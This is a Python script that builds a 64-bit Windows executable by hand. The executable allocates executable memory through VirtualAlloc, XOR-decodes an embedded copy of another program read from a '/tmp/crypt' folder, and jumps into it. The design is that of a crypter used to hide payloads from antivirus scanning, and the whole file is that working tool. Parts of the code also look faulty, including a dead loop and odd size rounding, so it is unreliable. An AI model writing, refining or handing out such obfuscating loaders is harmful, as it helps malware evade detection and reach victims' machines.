import struct

def pe64_import(sections, entry_rva, imports, image_base=0x140000000):
    """sections: list of (name, data, chars, rva). imports: (dll, [names], idata_rva)."""
    nsec=len(sections)
    hdr=bytearray(b'MZ'+b'\0'*0x3e); struct.pack_into('<I',hdr,0x3c,0x40)
    hdr+=b'PE\0\0'
    hdr+=struct.pack('<HHIIIHH',0x8664,nsec,0x5f000000,0,0,240,0x0022)
    opt=bytearray(240)
    struct.pack_into('<H',opt,0,0x20b); struct.pack_into('<I',opt,16,entry_rva)
    struct.pack_into('<Q',opt,24,image_base)
    struct.pack_into('<I',opt,32,0x1000); struct.pack_into('<I',opt,36,0x200)
    struct.pack_into('<H',opt,40,6); struct.pack_into('<H',opt,48,6)
    struct.pack_into('<H',opt,68,3); struct.pack_into('<I',opt,108,16)
    total=0
    raw=0x400; body=bytearray(); sh=bytearray()
    for (name,data,ch,rva) in sections:
        vs=len(data); fs=(len(data)+0x1ff)//0x200*0x200
        sh+=name.encode()[:8].ljust(8,b'\0')+struct.pack('<IIIIIIHHI',vs,rva,fs,raw,0,0,0,0,ch)
        body+=data+b'\0'*(fs-len(data)); raw+=fs
        total=max(total,rva+(vs+0xfff)//0xfff*0x1000)
    dll,names,idata_rva=imports
    struct.pack_into('<I',opt,56,total); struct.pack_into('<I',opt,60,0x400)
    # data dir 1 = import
    desc=20*(len(names)+1)
    ilt_rva=idata_rva+desc
    iat_rva=ilt_rva+8*(len(names)+1)
    hn_rva=iat_rva+8*(len(names)+1)
    hn=bytearray()
    hn_offs=[]
    for n in names:
        hn_offs.append(hn_rva+len(hn)); hn+=struct.pack('<H',0)+n.encode()+b'\0'
    dll_rva=hn_rva+len(hn)
    blob=bytearray()
    blob+=struct.pack('<IIIII',ilt_rva,0,0,dll_rva,iat_rva)+b'\0'*20
    for o in hn_offs: blob+=struct.pack('<Q',o)
    blob+=b'\0'*8
    for o in hn_offs: blob+=struct.pack('<Q',o)
    blob+=b'\0'*8
    blob+=hn+dll.encode()+b'\0'
    struct.pack_into('<II',opt,112+1*8,idata_rva,len(blob))
    out=bytes(hdr)+bytes(opt)+bytes(sh); out+=b'\0'*(0x400-len(out))
    out+=bytes(body)
    # patch idata into its section data
    sec_off=None
    for (name,data,ch,rva) in sections:
        if rva==idata_rva: sec_off=None
    # recompute raw offset of idata section
    raw=0x400
    for (name,data,ch,rva) in sections:
        if rva==idata_rva:
            out=out[:raw]+bytes(blob)+out[raw+len(blob):]
        raw+=(len(data)+0x1ff)//0x200*0x200
    return out

def stub_alloc(payload_va, n, key, size, iat_va, code_va, entry_delta=0):
    b=bytearray()
    b+=b'\x31\xc9'                        # xor ecx,ecx
    b+=b'\xba'+struct.pack('<I',size)     # mov edx,size
    b+=b'\x41\xb8'+struct.pack('<I',0x3000)
    b+=b'\x41\xb9'+struct.pack('<I',0x40)
    b+=b'\xff\x15'+struct.pack('<i', iat_va-(code_va+len(b)+6))  # call [rip+disp]
    b+=b'\x48\x89\xc3'                    # mov rbx,rax
    b+=b'\x48\x89\xc7'                    # mov rdi,rax
    b+=b'\x48\xbe'+struct.pack('<Q',payload_va)  # mov rsi, payload
    b+=b'\xb9'+struct.pack('<I',n)        # mov ecx,n
    loop=len(b)
    b+=b'\x8a\x06\x34'+bytes([key])+b'\x88\x07'
    b+=b'\x48\xff\xc6\x48\xff\xc7\xff\xc9'
    b+=b'\x75'+struct.pack('<b',loop-(len(b)+2))
    if entry_delta:
        b+=b'\x48\x81\xc3'+struct.pack('<I',entry_delta)  # add rbx, delta
    b+=b'\xff\xe3'                        # jmp rbx
    return bytes(b)

if __name__=='__main__':
    base=0x140000000
    inner=open('/tmp/crypt/inner1.exe','rb').read()
    key=0x77
    enc=bytes(c^key for c in inner)
    idata_rva=0x2000
    # placeholder sizes for the stub: assemble twice to get real length
    code_va=base+0x1000
    iat_va=base+idata_rva+20*2+16  # descriptor(40) + ilt(16) -> iat
    stub=stub_alloc(base+0x3000,len(enc),key,len(enc)+0x1000,iat_va,code_va)
    pe=pe64_import([('.text',stub,0x60000020,0x1000),
                    ('.idata',b'\0'*0x100,0xC0000040,idata_rva),
                    ('.data',enc,0xC0000040,0x3000)],
                   0x1000,('kernel32.dll',['VirtualAlloc'],idata_rva))
    open('/tmp/crypt/xoralloc.exe','wb').write(pe)
    print('wrote',len(pe),'stub',len(stub),'iat',hex(iat_va))
